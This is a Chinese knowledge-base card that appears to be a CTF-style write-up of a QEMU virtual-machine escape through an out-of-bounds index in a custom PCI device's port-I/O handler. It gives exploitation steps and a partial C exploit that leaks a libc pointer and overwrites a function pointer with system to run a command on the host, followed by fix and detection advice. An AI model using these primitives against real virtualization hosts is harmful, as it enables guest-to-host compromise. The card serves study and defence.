---
id: binary-pwn-sandbox-escape-qemu-pmio-indirect-index-oob-funcptr-system
title: QEMU 自定义 PCI 设备 PMIO 间接索引越界：端口 0 写入 addr 寄存器当 regs 下标，泄 srand 覆写 rand_r 为 system 逃逸
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-pmio-indirect-index-oob-function-pointer-escape
tags:
- qemu
- virtualization
- escape
- pci
- pmio
- oob
- function-pointer
- sandbox-escape
- iopl
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1252
  verified_at: '2026-12-14T13:59:15+08:00'
  notes: 已对照原文核对 STRNGState 布局（addr 0xAF0/regs 0xAF4/srand 0xBF8/rand_r 0xC08）、PMIO 间接索引源码、越界读写原语与 system 调用触发方式；设备为自定义（vendor 0x1234/device 0x11e9），无上游受影响版本区间，未设置 affected_versions
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-qemu-pmio-indirect-index-oob-funcptr-system/
draft: false
kb_aliases:
- QEMU PMIO 越界读写逃逸
- 设备 addr 寄存器间接索引 OOB
- PMIO 函数指针劫持 system
- QEMU 虚拟化逃逸 PMIO
- regs 数组越界改 rand_r
---

## 一句话结论

自定义 QEMU PCI 设备的 PMIO 处理函数不直接用端口偏移索引寄存器数组，而是用设备内 `addr` 寄存器（guest 写端口 0 即可赋值）右移两位作 `regs[]` 下标；PMIO 只注册 8 字节端口，但 `addr` 无上界，guest 可越界读写设备状态结构，泄露 `srand` 得 libc 基址、把相邻函数指针 `rand_r` 覆写为 `system`，再让 `regs[2]` 指向 `cat /root/flag` 并触发调用，在宿主 qemu 进程执行命令完成逃逸。

## 原理

- **设备模型在宿主用户态**：`pci_strng_realize` 用 `memory_region_init_io` 注册两块 BAR——BAR0 为 256 字节 MMIO（`strng_mmio_ops`），BAR1 为 8 字节 PMIO（`strng_pmio_ops`）。回调运行在宿主 qemu 进程，越界读写直接影响宿主内存。
- **结构布局**：`STRNGState` 中 `pdev`(0x8F0) 后依次是 `mmio`/`pmio` MemoryRegion、`addr`(0xAF0)、`regs[64]`（256 字节，0xAF4–0xBF4），紧跟三个函数指针 `srand`(0xBF8)、`rand`(0xC00)、`rand_r`(0xC08)。
- **MMIO 是安全的**：`strng_mmio_read/write` 直接用传入 `addr>>2` 索引 `regs`，而 MMIO BAR 大小恰为 256，PCI 层会把越界端口访问挡掉，`addr` 无法超过 0xFF，索引被 BAR 大小天然限制。
- **PMIO 的间接索引是漏洞点**：PMIO 只暴露 8 个端口（0 和 4）：
  - 写端口 0：`opaque->addr = val`（完全可控）；
  - 读写端口 4：先取 `reg_addr = opaque->addr`，`reg_addr & 3` 为 0 时以 `regs[reg_addr >> 2]` 为下标读写，其中 `idx==1` 调 `rand`、`idx==3` 调 `rand_r(&regs[2])` 并回写 `regs[3]`、`idx<1` 调 `srand`，其余直接 `regs[idx]=val`。
  - BAR 大小只限制“端口地址”，不限制“设备内 addr 寄存器”；`addr` 可设为 0xFFFFFFFF，`regs[addr>>2]` 即任意偏移读写，越过 256 字节的 regs 落入后续函数指针。
- **泄露与劫持**：越界读 `srand` 槽位得到 libc 中 `srand` 地址，减去其 libc 偏移得 libc base，进而算出 `system`；越界写把 `rand_r` 槽位覆盖为 `system`。把命令字符串按 32 位块写进 `regs[2]` 起始处（`system` 调用时参数是 `&regs[2]`），再触发 `rand_r(&regs[2])` 分支（MMIO 写偏移 0xC 即 `idx==3`），等价于 `system("cat /root/flag")`。
- **为什么能逃逸**：guest 内 root 通过 `iopl(3)`/`outl` 访问 PMIO 端口是合法的硬件访问；漏洞在于设备模拟代码把可控的全局 `addr` 当数组下标且无上下界检查，最终改写宿主进程的函数指针。

## 触发条件

- guest 内存在该自定义 PCI 设备（案例 vendor `0x1234`、device `0x11e9`，`lspci` 可见），且 guest 有 root（PMIO 访问需 `iopl(3)`，MMIO 需打开 sysfs `resource0`）。
- 宿主 QEMU 未启用阻断端口 I/O 或 sysfs 映射的沙箱策略（如 `-sandbox`/seccomp 限制）。
- 宿主 qemu 进程可解析并执行 `system`（常规 libc 环境）；攻击者可通过越界读泄露函数指针以对抗宿主 ASLR。

## 利用步骤

1. guest 内 `lspci -v -s 00:03.0` 确认设备 `1234:11e9`，记下 MMIO 地址（`resource0`，256 字节）与 I/O 端口（`resource1`，8 字节，案例 `0xc050`）。
2. 访问准备：MMIO 用 `open("/sys/devices/pci0000:00/0000:00:03.0/resource0")` + `mmap`；PMIO 用 `iopl(3)` 后 `outl(val, port)`/`inl(port)`。
3. 封装越界原语：
   ```c
   uint32_t pmio_arbread(uint32_t offset) {
       pmio_write(pmio_base + 0, offset);   // opaque->addr = offset
       return pmio_read(pmio_base + 4);     // regs[offset>>2]
   }
   void pmio_abwrite(uint32_t offset, uint32_t value) {
       pmio_write(pmio_base + 0, offset);
       pmio_write(pmio_base + 4, value);    // regs[offset>>2] = value
   }
   ```
4. 用 MMIO 写把 `cat /root/flag` 写入 `regs[2]` 起始处（作为 system 的参数字符串）。
5. 越界读 `srand` 槽位（`regs` 起点 +0x104）得到 srand 地址，减 libc 偏移得 libc base，算出 `system`；越界写 `rand_r` 槽位（+0x114）为 `system`。
6. 触发：MMIO 写偏移 0xC（`idx==3` 分支）执行 `opaque->rand_r(&opaque->regs[2])`，即 `system("cat /root/flag")`，flag 回显到串口/宿主 stdout，逃逸完成。
7. 调试：`ps -ax|grep qemu` 找宿主进程，`sudo gdb -attach <pid>`，在 `strng_pmio_write/read`、`strng_mmio_write` 下断点；有符号时 `print *(STRNGState*)$rdi` 直接看 `addr`/`regs`/函数指针。

## PoC

```c
// guest 侧 exp 骨架（偏移/端口按案例环境）
#include <stdint.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/io.h>

static unsigned char *mmio_mem;
static uint32_t pmio_base = 0xc050;

static void mmio_write(uint32_t addr, uint32_t value) { *((uint32_t *)(mmio_mem + addr)) = value; }
static uint32_t mmio_read(uint32_t addr) { return *((uint32_t *)(mmio_mem + addr)); }
static void pmio_write(uint32_t addr, uint32_t value) { outl(value, addr); }
static uint32_t pmio_read(uint32_t addr) { return (uint32_t)inl(addr); }

static uint32_t pmio_arbread(uint32_t offset) { pmio_write(pmio_base + 0, offset); return pmio_read(pmio_base + 4); }
static void pmio_abwrite(uint32_t offset, uint32_t value) { pmio_write(pmio_base + 0, offset); pmio_write(pmio_base + 4, value); }

int main(void) {
    int fd = open("/sys/devices/pci0000:00/0000:00:03.0/resource0", O_RDWR | O_SYNC);
    mmio_mem = mmap(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    iopl(3);
    // 1) 把 "cat /root/flag" 写入 regs[2] 起始
    // 2) srand_leak = pmio_arbread(0x104); libc = srand_leak - offset_srand; system = libc + offset_system
    // 3) pmio_abwrite(0x114, (uint32_t)system); pmio_abwrite(0x118, (uint32_t)(system >> 32))
    // 4) mmio_write(0xC, 0);  // idx==3 → rand_r(&regs[2]) == system("cat /root/flag")
}
```

## 变体与关联

- **与 MMIO 直索引 OOB 的区别**：库内 `binary-pwn-sandbox-escape-qemu-pci-mmio-oob-function-pointer-escape` 是 `buffer[index]` 直索引且无界；本卡的越界来自“端口偏移被内部 addr 寄存器间接化”，BAR 大小无法约束，审计时需专门检查 PMIO 回调里是否把设备内寄存器当索引。
- **同族**：QEMU tulip 描述符长度未校验、vexx CMB 偏移越界、DMA buffer 索引越界、EHCI 控制传输越界等均为“设备结构相邻函数指针被越界写后改 system”的逃逸套路，终点相同，入口各异。
- **变体**：`rand_r` 也可换成任意相邻函数指针（`srand`/`rand`）；参数可直接复用 `regs[2]` 缓冲区，也可把命令写入结构内其他可控区域并把指针槽改成其地址。
- **修复**：PMIO 回调对 `opaque->addr` 做上界/对齐校验（`addr >> 2 < ARRAY_SIZE(regs)`）；函数指针与数据数组隔离布局；QEMU 启用 `-sandbox`/seccomp 限制宿主进程系统调用。

## 检测与防御

- 检测：审计 QEMU 设备 PMIO/MMIO 回调中的间接索引（内部 index/addr 寄存器、`>> 2` 后直接下标数组）是否校验上界；guest 侧监控对 PCI resource 与 iopl 的异常访问。
- 防御：设备代码严格边界检查；虚拟化平台启用 QEMU 沙箱（`-sandbox on`）、seccomp 与最小权限；自定义设备仅在有审计的版本中部署，guest 不向不可信用户提供 root/设备访问。
